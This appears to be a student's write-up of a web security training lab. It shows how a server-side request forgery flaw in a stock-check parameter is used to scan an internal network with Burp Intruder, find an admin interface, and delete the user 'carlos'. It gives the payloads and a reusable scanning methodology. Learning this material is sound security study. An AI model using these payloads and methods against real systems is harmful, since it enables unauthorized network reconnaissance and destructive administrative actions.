## 📌 Lab Overview

This lab contains a **stock check** feature that fetches data from an internal system.

The application allows the user to control the URL supplied through the `stockApi` parameter.

The objective is to:

1. Scan the internal `192.168.0.X` range.
    
2. Find an admin interface running on port `8080`.
    
3. Use the internal admin interface to delete the user `carlos`.
    

---

## 🎯 Vulnerability

**Server-Side Request Forgery (SSRF)**

The vulnerable functionality is:

```http
POST /product/stock HTTP/2
```

The request contains:

```text
stockApi=http%3A%2F%2F192.168.0.1%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

After URL decoding:

```text
stockApi=http://192.168.0.1:8080/product/stock/check?productId=1&storeId=1
```

The important point is that the server makes an HTTP request to the URL supplied through `stockApi`.

---

# 🔍 Initial Testing

I first tested the internal IP range by replacing the destination with:

```text
http://192.168.0.X
```

The application returned:

```http
HTTP/2 500 Internal Server Error
```

This indicates that simply using an arbitrary IP is not enough. We need to identify which internal host is actually running the relevant service.

---

## Testing Port 8080

The lab specifically tells us that the admin interface is running on port:

```text
8080
```

I tested:

```text
http://192.168.0.1:8080
```

The response was:

```http
HTTP/2 400 Bad Request

"Missing parameter"
```

This is an interesting response because it indicates that the request reached a service, but the service expected additional parameters.

However, the target admin interface is not necessarily on `192.168.0.1`.

---

# 🧪 Scanning the Internal Network

The target range is:

```text
192.168.0.1
-
192.168.0.255
```

I used **Burp Intruder** to scan the last octet.

The request was configured approximately as:

```http
POST /product/stock HTTP/2

stockApi=http://192.168.0.§1§:8080/admin
```

The payload was:

```text
1
2
3
...
255
```

The objective was to identify a response that differed from the normal `500` responses.

---

# 🎯 Finding the Internal Admin Server

During the Intruder scan, the following host returned:

```text
192.168.0.86:8080
```

with:

```http
HTTP/2 200 OK
```

Therefore:

```text
192.168.0.86
```

was identified as the internal server hosting the admin interface.

The SSRF request was:

```text
stockApi=http://192.168.0.86:8080/admin
```

---

# 🔓 Accessing the Admin Interface

After identifying the internal server, I accessed:

```text
http://192.168.0.86:8080/admin
```

through the vulnerable `stockApi` parameter.

The response exposed the admin functionality.

The page contained a link similar to:

```html
<a href="/http://192.168.0.86:8080/admin/delete?username=carlos">
```

This revealed the endpoint used to delete the user `carlos`.

The important part is:

```text
/admin/delete?username=carlos
```

---

# 💥 Exploitation

The final SSRF request targeted the internal admin deletion functionality.

Conceptually:

```text
http://192.168.0.86:8080/admin/delete?username=carlos
```

The vulnerable application then made the request internally.

This resulted in the deletion of:

```text
carlos
```

and the lab was solved.

---

# 🧠 Attack Flow

The complete attack chain was:

```text
Stock Check
     │
     ▼
stockApi parameter
     │
     ▼
SSRF
     │
     ▼
192.168.0.0/24
     │
     ▼
Scan port 8080
     │
     ▼
192.168.0.86:8080
     │
     ▼
/admin
     │
     ▼
Find delete functionality
     │
     ▼
/admin/delete?username=carlos
     │
     ▼
Delete carlos
```

---

# 🔬 Why the Scanning Works

The vulnerability allows us to make the application server send requests to arbitrary internal IP addresses.

From the attacker's perspective:

```text
Attacker
   │
   │ POST /product/stock
   ▼
Vulnerable Server
   │
   ├──► 192.168.0.1:8080
   ├──► 192.168.0.2:8080
   ├──► 192.168.0.3:8080
   │
   ...
   │
   └──► 192.168.0.86:8080
             │
             ▼
          Admin UI
```

The attacker cannot directly access the internal network, but the vulnerable server can.

Therefore, the SSRF becomes an internal network scanner.

---

# 📊 Response Differentiation

When performing SSRF-based internal scanning, the response itself can reveal which hosts are alive.

For example:

|Target|Response|Interpretation|
|---|---|---|
|`192.168.0.X:8080`|`500`|Request failed / host unavailable|
|`192.168.0.1:8080`|`400 Missing parameter`|A service responded|
|`192.168.0.86:8080/admin`|`200 OK`|Admin interface found|

The important technique is to look for **response differences**, not just `200 OK`.

Useful indicators include:

```text
HTTP status
Response length
Response body
Error messages
Response time
Redirects
Headers
```

---

# 🛠️ Burp Intruder Method

### Step 1 — Send the request to Intruder

Start with:

```http
POST /product/stock HTTP/2
```

and:

```text
stockApi=http://192.168.0.0:8080/admin
```

---

### Step 2 — Mark the IP octet

Set the payload position around the final octet:

```text
http://192.168.0.§1§:8080/admin
```

---

### Step 3 — Payload

Use:

```text
1
2
3
...
255
```

---

### Step 4 — Analyze results

Sort/filter the results by:

```text
Status
Length
```

Look for responses that differ significantly from the normal responses.

In this lab:

```text
192.168.0.86:8080
```

returned:

```text
200 OK
```

which identified the target.

---

# 📝 Important Lessons

## 1. SSRF can be used for internal reconnaissance

SSRF isn't only about accessing `localhost`.

It can also be used to probe internal networks:

```text
192.168.0.0/24
10.0.0.0/8
172.16.0.0/12
```

depending on the target environment.

---

## 2. Port scanning through SSRF

If the application lets you control both:

```text
Host
Port
```

you can potentially use it to discover internal services.

In this lab:

```text
192.168.0.X:8080
```

was the target.

---

## 3. Response differences are extremely valuable

A `500` does not necessarily mean that the entire SSRF attempt failed.

Compare:

```text
500
500
500
500
400
500
200
500
```

The unusual response can reveal a live service.

---

## 4. Enumerate after finding a live host

Once a live internal server is discovered, don't stop at the initial response.

Try to understand what functionality is exposed:

```text
/admin
/login
/api
/management
/status
```

In this lab:

```text
/admin
```

revealed the administrative functionality.

---

# 🧪 Methodology

A reusable SSRF internal-network methodology:

```text
1. Identify a server-side URL fetcher
        ↓
2. Confirm SSRF
        ↓
3. Identify the internal network range
        ↓
4. Identify interesting ports
        ↓
5. Scan hosts
        ↓
6. Compare responses
        ↓
7. Identify live services
        ↓
8. Enumerate exposed endpoints
        ↓
9. Identify sensitive functionality
        ↓
10. Validate impact safely
```

---

# 🔑 Lab Summary

**Lab:**

```text
Basic SSRF against another back-end system
```

**Vulnerability:**

```text
SSRF
```

**Vulnerable parameter:**

```text
stockApi
```

**Internal range:**

```text
192.168.0.X
```

**Target port:**

```text
8080
```

**Discovered host:**

```text
192.168.0.86
```

**Admin interface:**

```text
/admin
```

**Sensitive functionality discovered:**

```text
/admin/delete?username=carlos
```

**Impact:**

The SSRF vulnerability allowed access to an internal administrative interface that was not directly exposed to the attacker. The internal interface could then be used to delete the user `carlos`.

---

## 🧠 Key Concept

> **SSRF can turn a server-side URL fetcher into an internal network reconnaissance and exploitation primitive.**

The important mindset is:

```text
Can I control the destination?
        ↓
Can I reach internal hosts?
        ↓
Can I distinguish live services?
        ↓
What functionality does the service expose?
        ↓
Can that functionality produce meaningful impact?
```